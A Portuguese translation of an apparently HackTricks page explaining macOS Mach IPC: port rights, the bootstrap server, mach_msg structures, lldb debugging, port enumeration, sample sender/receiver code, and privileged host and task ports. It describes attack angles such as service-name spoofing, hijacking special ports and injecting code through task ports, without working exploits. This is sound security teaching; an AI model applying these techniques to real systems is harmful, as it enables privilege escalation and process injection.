# <span class="translation-source-anchor" id="macos-ipc---comunicação-entre-processos"></span><span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>IPC do macOS - Comunicação entre processos

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mensagens-mach-via-ports"></span><span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Mensagens Mach via portas

### <span class="translation-source-anchor" id="basic-information"></span>Informações básicas

O Mach usa **tarefas** como a **menor unidade** para compartilhar recursos, e cada tarefa pode conter **várias threads**. Essas **tarefas e threads são mapeadas em uma proporção de 1:1 para processos e threads POSIX**.

A comunicação entre tarefas ocorre por meio da Comunicação entre Processos (IPC) do Mach, utilizando canais de comunicação unidirecionais. **As mensagens são transferidas entre portas**, que funcionam como **filas de mensagens** gerenciadas pelo kernel.

Uma **porta** é o elemento **básico** da IPC do Mach. Ela pode ser usada para **enviar e receber** mensagens.

Cada processo tem uma **tabela IPC**; nela, é possível encontrar as **portas Mach do processo**. O nome de uma porta Mach é, na verdade, um número (um ponteiro para o objeto do kernel).

Um processo também pode enviar um nome de porta com alguns direitos **para uma tarefa diferente**, e o kernel fará com que essa entrada apareça na **tabela IPC da outra tarefa**.

### <span class="translation-source-anchor" id="direitos-de-port"></span><span class="translation-source-anchor" id="port-rights"></span>Direitos de porta

Os direitos de porta, que definem quais operações uma tarefa pode realizar, são essenciais para essa comunicação. Os possíveis **direitos de porta** são ([definições daqui](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Direito de recebimento**, que permite receber mensagens enviadas à porta. As portas Mach são filas MPSC (múltiplos produtores, um único consumidor), o que significa que pode haver **apenas um direito de recebimento para cada porta** em todo o sistema (ao contrário dos pipes, em que vários processos podem manter descritores de arquivo para a extremidade de leitura de um mesmo pipe).
  - Uma **tarefa com o direito de recebimento** pode receber mensagens e **criar direitos de envio**, permitindo que envie mensagens. Originalmente, somente a **própria tarefa tem o direito de recebimento sobre sua porta**.
  - Se o proprietário do direito de recebimento **morrer** ou encerrá-la, o **direito de envio se torna inutilizável (nome morto).**
- **Direito de envio**, que permite enviar mensagens à porta.
  - O direito de envio pode ser **clonado**, de modo que uma tarefa que possui um direito de envio pode cloná-lo e **concedê-lo a uma terceira tarefa**.
  - Observe que os **direitos de porta** também podem ser **passados** por meio de mensagens Mach.
- **Direito de envio único**, que permite enviar uma mensagem à porta e, em seguida, desaparece.
  - Esse direito **não pode** ser **clonado**, mas pode ser **movido**.
- **Direito de conjunto de portas**, que representa um _conjunto de portas_, e não uma única porta. Retirar uma mensagem de um conjunto de portas significa retirar uma mensagem de uma das portas que ele contém. Conjuntos de portas podem ser usados para escutar várias portas simultaneamente, de forma muito parecida com `select`/`poll`/`epoll`/`kqueue` no Unix.
- **Nome morto**, que não é um direito de porta real, mas apenas um marcador. Quando uma porta é destruída, todos os direitos de porta existentes para ela se transformam em nomes mortos.

**As tarefas podem transferir direitos SEND para outras**, permitindo que elas enviem mensagens de volta. **Os direitos SEND também podem ser clonados, de modo que uma tarefa pode duplicar e conceder o direito a uma terceira tarefa**. Isso, combinado com um processo intermediário conhecido como **servidor bootstrap**, permite uma comunicação eficaz entre tarefas.

### <span class="translation-source-anchor" id="file-ports"></span>Portas de arquivo

As portas de arquivo permitem encapsular descritores de arquivo em portas Mach (usando direitos de porta Mach). É possível criar um `fileport` a partir de um descritor de arquivo fornecido com `fileport_makeport` e criar um descritor de arquivo a partir de um `fileport` com `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>Estabelecendo uma comunicação

Como mencionado anteriormente, é possível enviar direitos usando mensagens Mach; no entanto, **não é possível enviar um direito sem já ter um direito** para enviar uma mensagem Mach. Então, como a primeira comunicação é estabelecida?

Para isso, o **servidor bootstrap** (**launchd** no macOS) está envolvido. Como **qualquer pessoa pode obter um direito SEND para o servidor bootstrap**, é possível pedir a ele um direito para enviar uma mensagem a outro processo:

1. A tarefa **A** cria uma **nova porta**, obtendo o **direito RECEIVE** sobre ela.
2. A tarefa **A**, por ser titular do direito RECEIVE, **gera um direito SEND para a porta**.
3. A tarefa **A** estabelece uma **conexão** com o **servidor bootstrap** e **envia a ele o direito SEND** para a porta que gerou no início.
   - Lembre-se de que qualquer pessoa pode obter um direito SEND para o servidor bootstrap.
4. A tarefa A envia uma mensagem `bootstrap_register` ao servidor bootstrap para **associar a porta fornecida a um nome**, como `com.apple.taska`
5. A tarefa **B** interage com o **servidor bootstrap** para fazer uma **busca bootstrap pelo nome** do serviço (`bootstrap_lookup`). Para que o servidor bootstrap possa responder, a tarefa B enviará a ele um **direito SEND para uma porta que criou anteriormente**, dentro da mensagem de busca. Se a busca for bem-sucedida, o **servidor duplica o direito SEND** recebido da tarefa A e **o transmite à tarefa B**.
   - Lembre-se de que qualquer pessoa pode obter um direito SEND para o servidor bootstrap.
6. Com esse direito SEND, a **tarefa B** pode **enviar** uma **mensagem** **à tarefa A**.
7. Para uma comunicação bidirecional, geralmente a tarefa **B** gera uma nova porta com um direito **RECEIVE** e um direito **SEND**, e concede o **direito SEND à tarefa A** para que ela possa enviar mensagens à tarefa B (comunicação bidirecional).

O servidor bootstrap **não consegue autenticar** o nome de serviço reivindicado por uma tarefa. Isso significa que uma **tarefa** poderia potencialmente **se passar por qualquer tarefa do sistema**, por exemplo, **reivindicando falsamente o nome de um serviço de autorização** e, em seguida, aprovando todas as solicitações.

Em seguida, a Apple armazena os **nomes dos serviços fornecidos pelo sistema** em arquivos de configuração seguros, localizados em diretórios **protegidos pelo SIP**: `/System/Library/LaunchDaemons` e `/System/Library/LaunchAgents`. Junto com cada nome de serviço, o **binário associado também é armazenado**. O servidor bootstrap cria e mantém um **direito RECEIVE para cada um desses nomes de serviço**.

Para esses serviços predefinidos, o **processo de busca é um pouco diferente**. Quando um nome de serviço é buscado, o launchd inicia o serviço dinamicamente. O novo fluxo de trabalho é o seguinte:

- A tarefa **B** inicia uma **busca** bootstrap por um nome de serviço.
- O **launchd** verifica se a tarefa está em execução e, se não estiver, **inicia-a**.
- A tarefa **A** (o serviço) realiza um **check-in bootstrap** (`bootstrap_check_in()`). Nesse momento, o servidor **bootstrap** cria um direito SEND, mantém esse direito e **transfere o direito RECEIVE para a tarefa A**.
- O launchd duplica o **direito SEND e o envia à tarefa B**.
- A tarefa **B** gera uma nova porta com um direito **RECEIVE** e um direito **SEND**, e concede o **direito SEND à tarefa A** (o serviço) para que ela possa enviar mensagens à tarefa B (comunicação bidirecional).

No entanto, esse processo se aplica apenas a tarefas predefinidas do sistema. As tarefas que não são do sistema continuam operando conforme descrito originalmente, o que poderia permitir a falsificação de identidade.

> [!CAUTION]
> Portanto, o launchd nunca deve falhar, ou todo o sistema falhará.

### <span class="translation-source-anchor" id="a-mach-message"></span>Uma mensagem Mach

[Encontre mais informações aqui](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

A função `mach_msg`, essencialmente uma chamada de sistema, é usada para enviar e receber mensagens Mach. A função exige que a mensagem a ser enviada seja fornecida como argumento inicial. Essa mensagem deve começar com uma estrutura `mach_msg_header_t`, seguida pelo conteúdo real da mensagem. A estrutura é definida da seguinte forma:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Processos que possuem um _**direito de recebimento**_ podem receber mensagens em uma porta Mach. Por outro lado, os **remetentes** recebem um _**direito de envio**_ ou um _**direito de envio único**_. O direito de envio único serve exclusivamente para enviar uma única mensagem, após o que se torna inválido.<sup>[[11]](#references)</sup>

O campo inicial **`msgh_bits`** é um bitmap:

- O primeiro bit (o mais significativo) é usado para indicar que uma mensagem é complexa (falaremos mais sobre isso abaixo)
- O 3º e o 4º são usados pelo kernel
- Os **5 bits menos significativos do 2º byte** podem ser usados para o **voucher**: outro tipo de porta para enviar pares chave/valor.
- Os **5 bits menos significativos do 3º byte** podem ser usados para a **porta local**
- Os **5 bits menos significativos do 4º byte** podem ser usados para a **porta remota**

Os tipos que podem ser especificados nas portas voucher, local e remota são (de [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Por exemplo, `MACH_MSG_TYPE_MAKE_SEND_ONCE` pode ser usado para **indicar** que um **direito** de **envio único** deve ser derivado e transferido para esta porta. Também é possível especificar `MACH_PORT_NULL` para impedir que o destinatário possa responder.

Para possibilitar uma **comunicação bidirecional** simples, um processo pode especificar uma **mach port** no **cabeçalho da mensagem** mach, chamada _porta de resposta_ (**`msgh_local_port`**), para a qual o **receptor** da mensagem pode **enviar uma resposta** a essa mensagem.

> [!TIP]
> Observe que esse tipo de comunicação bidirecional é usado em mensagens XPC que esperam uma resposta (`xpc_connection_send_message_with_reply` e `xpc_connection_send_message_with_reply_sync`). Mas **geralmente são criadas portas diferentes**, conforme explicado anteriormente, para estabelecer a comunicação bidirecional.

Os outros campos do cabeçalho da mensagem são:

- `msgh_size`: o tamanho do pacote inteiro.
- `msgh_remote_port`: a porta pela qual esta mensagem é enviada.
- `msgh_voucher_port`: [mach vouchers](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: o ID desta mensagem, que é interpretado pelo receptor.

> [!CAUTION]
> Observe que **mensagens mach são enviadas por uma `mach port`**, que é um canal de comunicação de **receptor único** e **múltiplos emissores**, integrado ao kernel mach. **Vários processos** podem **enviar mensagens** para uma mach port, mas, a qualquer momento, apenas **um único processo pode ler** dela.

As mensagens são então formadas pelo cabeçalho **`mach_msg_header_t`**, seguido pelo **corpo** e pelo **trailer** (se houver), e podem conceder permissão para respondê-las. Nesses casos, o kernel só precisa passar a mensagem de uma tarefa para outra.

Um **trailer** é **uma informação adicionada à mensagem pelo kernel** (não pode ser definido pelo usuário) que pode ser solicitada no recebimento da mensagem com as flags `MACH_RCV_TRAILER_<trailer_opt>` (há diferentes informações que podem ser solicitadas).

#### <span class="translation-source-anchor" id="complex-messages"></span>Mensagens complexas

No entanto, existem outras mensagens mais **complexas**, como aquelas que passam direitos adicionais de porta ou compartilham memória, nas quais o kernel também precisa enviar esses objetos ao destinatário. Nesses casos, o bit mais significativo do cabeçalho `msgh_bits` é definido.

Os descritores que podem ser passados são definidos em [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

Em 32 bits, todos os descritores têm 12B e o tipo do descritor fica no 11º. Em 64 bits, os tamanhos variam.

> [!CAUTION]
> O kernel copiará os descritores de uma tarefa para outra, mas primeiro **criará uma cópia na memória do kernel**. Essa técnica, conhecida como "Feng Shui", foi abusada em vários exploits para fazer o **kernel copiar dados para a própria memória**, fazendo com que um processo envie descritores para si mesmo. Então, o processo pode receber as mensagens (o kernel as liberará).
>
> Também é possível **enviar direitos de porta para um processo vulnerável**, e os direitos de porta simplesmente aparecerão no processo (mesmo que ele não esteja lidando com eles).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>APIs de Mac Ports

Observe que as portas estão associadas ao namespace da tarefa; portanto, para criar ou pesquisar uma porta, o namespace da tarefa também é consultado (mais informações em `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Cria** uma porta.
  - `mach_port_allocate` também pode criar um **conjunto de portas**: direito de recebimento sobre um grupo de portas. Sempre que uma mensagem é recebida, a porta de onde ela veio é indicada.
- `mach_port_allocate_name`: Altera o nome da porta (por padrão, um inteiro de 32 bits)
- `mach_port_names`: Obtém nomes de portas de um alvo
- `mach_port_type`: Obtém os direitos de uma tarefa sobre um nome
- `mach_port_rename`: Renomeia uma porta (como dup2 para FDs)
- `mach_port_allocate`: Aloca um novo RECEIVE, PORT_SET ou DEAD_NAME
- `mach_port_insert_right`: Cria um novo direito em uma porta na qual você tem RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Funções usadas para **enviar e receber mensagens mach**. A versão overwrite permite especificar um buffer diferente para a recepção da mensagem (a outra versão simplesmente o reutiliza).

### <span class="translation-source-anchor" id="debug-de-mach_msg"></span><span class="translation-source-anchor" id="debug-mach_msg"></span>Depurar mach_msg

Como as funções **`mach_msg`** e **`mach_msg_overwrite`** são usadas para enviar e receber mensagens, definir um breakpoint nelas permitiria inspecionar as mensagens enviadas e recebidas.

Por exemplo, comece a depurar qualquer aplicativo que você possa depurar, pois ele carregará **`libSystem.B`, que usará essa função**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Para obter os argumentos de **`mach_msg`**, verifique os registradores. Estes são os argumentos (de [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Obtenha os valores dos registros:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Inspecione o cabeçalho da mensagem verificando o primeiro argumento:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Esse tipo de `mach_msg_bits_t` é muito comum para permitir uma resposta.

### <span class="translation-source-anchor" id="enumerar-ports"></span><span class="translation-source-anchor" id="enumerate-ports"></span>Enumerar portas

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

O **name** é o nome padrão atribuído à porta (observe como ele **aumenta** nos primeiros 3 bytes). O **`ipc-object`** é o **identificador** exclusivo **ofuscado** da porta.\
Observe também como as portas com apenas o direito **`send`** **identificam o proprietário** delas (nome da porta + pid).\
Observe também o uso de **`+`** para indicar **outras tarefas conectadas à mesma porta**.

Também é possível usar [**procesxp**](https://www.newosxbook.com/tools/procexp.html) para ver também os **nomes dos serviços registrados** (com SIP desativado devido à necessidade de `com.apple.system-task-port`):

```
procesp 1 ports
```

Você pode instalar esta ferramenta no iOS baixando-a de [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Exemplo de código

Observe como o **remetente** **aloca** uma porta, cria um **direito de envio** para o nome `org.darlinghq.example` e o envia ao **servidor bootstrap**, enquanto o remetente solicita o **direito de envio** desse nome e o usa para **enviar uma mensagem**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Portas privilegiadas

Algumas portas especiais permitem que uma tarefa **execute determinadas ações sensíveis ou acesse determinados dados sensíveis** quando possui direitos **SEND** sobre elas. Essas portas são interessantes do ponto de vista de um invasor tanto por seus recursos quanto pela possibilidade de **compartilhar direitos SEND entre tarefas**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Portas especiais do host

Essas portas são representadas por um número.

É possível obter direitos **SEND** chamando **`host_get_special_port`** e direitos **RECEIVE** chamando **`host_set_special_port`**. No entanto, ambas as chamadas exigem a porta **`host_priv`**, à qual somente o root pode ter acesso. Além disso, no passado, o root podia chamar **`host_set_special_port`** e sequestrar portas arbitrárias, o que permitia, por exemplo, contornar assinaturas de código sequestrando `HOST_KEXTD_PORT` (o SIP agora impede isso).

Elas são divididas em 2 grupos: **as primeiras 7 portas pertencem ao kernel**, sendo a 1 `HOST_PORT`, a 2 `HOST_PRIV_PORT`, a 3 `HOST_IO_MASTER_PORT` e a 7 `HOST_MAX_SPECIAL_KERNEL_PORT`.\
As que começam **a partir do** número **8** são **de propriedade de daemons do sistema** e podem ser encontradas declaradas em [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Porta do host**: Se um processo tiver o privilégio **SEND** sobre essa porta, ele poderá obter **informações** sobre o **sistema**, chamando rotinas como:
  - `host_processor_info`: Obter informações do processador
  - `host_info`: Obter informações do host
  - `host_virtual_physical_table_info`: Tabela de páginas virtual/física (requer MACH_VMDEBUG)
  - `host_statistics`: Obter estatísticas do host
  - `mach_memory_info`: Obter o layout da memória do kernel
- **Porta Host Priv**: Um processo com direito **SEND** sobre essa porta pode executar **ações privilegiadas**, como mostrar dados de inicialização ou tentar carregar uma extensão do kernel. O **processo precisa ser root** para obter essa permissão.
  - Além disso, para chamar a API **`kext_request`**, são necessários outros entitlements **`com.apple.private.kext*`**, concedidos apenas a binários da Apple.
  - Outras rotinas que podem ser chamadas são:
    - `host_get_boot_info`: Obter `machine_boot_info()`
    - `host_priv_statistics`: Obter estatísticas privilegiadas
    - `vm_allocate_cpm`: Alocar memória física contígua
    - `host_processors`: Enviar direito aos processadores do host
    - `mach_vm_wire`: Tornar a memória residente
  - Como o **root** pode acessar essa permissão, ele poderia chamar `host_set_[special/exception]_port[s]` para **sequestrar portas especiais ou de exceção do host**.

É possível **ver todas as portas especiais do host** executando:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="portas-especiais-de-task"></span><span class="translation-source-anchor" id="task-special-ports"></span>Portas especiais de tarefas

Estas são portas reservadas para serviços conhecidos. É possível obtê-las/defini-las chamando `task_[get/set]_special_port`. Elas podem ser encontradas em `task_special_ports.h`:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

De [aqui](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[direito de envio da própria tarefa]: A porta usada para controlar esta tarefa. Usada para enviar mensagens que afetam a tarefa. Esta é a porta retornada por **mach_task_self (consulte Portas de tarefa abaixo)**.
- **TASK_BOOTSTRAP_PORT**\[direito de envio bootstrap]: A porta bootstrap da tarefa. Usada para enviar mensagens solicitando o retorno de outras portas de serviços do sistema.
- **TASK_HOST_NAME_PORT**\[direito de envio da própria máquina]: A porta usada para solicitar informações sobre a máquina que a contém. Esta é a porta retornada por **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[direito de envio do ledger]: A porta que nomeia a origem da qual esta tarefa obtém sua memória kernel wired.
- **TASK_PAGED_LEDGER_PORT**\[direito de envio do ledger]: A porta que nomeia a origem da qual esta tarefa obtém sua memória gerenciada padrão.

### <span class="translation-source-anchor" id="task-ports"></span>Portas de tarefa

Originalmente, Mach não tinha “processos”; tinha “tarefas”, que eram consideradas mais como contêineres de threads. Quando Mach foi combinado com BSD, **cada tarefa foi associada a um processo BSD**. Portanto, cada processo BSD tem os detalhes necessários para ser um processo, e cada tarefa Mach também tem seu funcionamento interno (exceto o inexistente pid 0, que é o `kernel_task`).

Há duas funções muito interessantes relacionadas a isso:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Obtém um direito SEND para a porta da tarefa relacionada ao `pid` especificado e o entrega ao `target_task_port` indicado (que geralmente é a tarefa chamadora, que usou `mach_task_self()`, mas também pode ser uma porta SEND para outra tarefa).
- `pid_for_task(task, &pid)`: Dado um direito SEND para uma tarefa, encontra a qual PID essa tarefa está relacionada.

Para realizar ações dentro da tarefa, a tarefa precisava de um direito `SEND` para si mesma, chamando `mach_task_self()` (que usa `task_self_trap` (28)). Com essa permissão, uma tarefa pode realizar várias ações, como:

- `task_threads`: Obtém direitos SEND para todas as portas de tarefa das threads da tarefa
- `task_info`: Obtém informações sobre uma tarefa
- `task_suspend/resume`: Suspende ou retoma uma tarefa
- `task_[get/set]_special_port`
- `thread_create`: Cria uma thread
- `task_[get/set]_state`: Controla o estado da tarefa
- e mais, que podem ser encontrados em [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Observe que, com um direito SEND para a porta de tarefa de uma **tarefa diferente**, é possível realizar essas ações nessa outra tarefa.

Além disso, a porta de tarefa também é a porta **`vm_map`**, que permite que um chamador **leia e manipule a memória** dentro de uma tarefa com funções como `vm_read()` e `vm_write()`. Isso significa que uma tarefa com direitos SEND para a porta de tarefa de outra tarefa pode **injetar código nessa tarefa**.

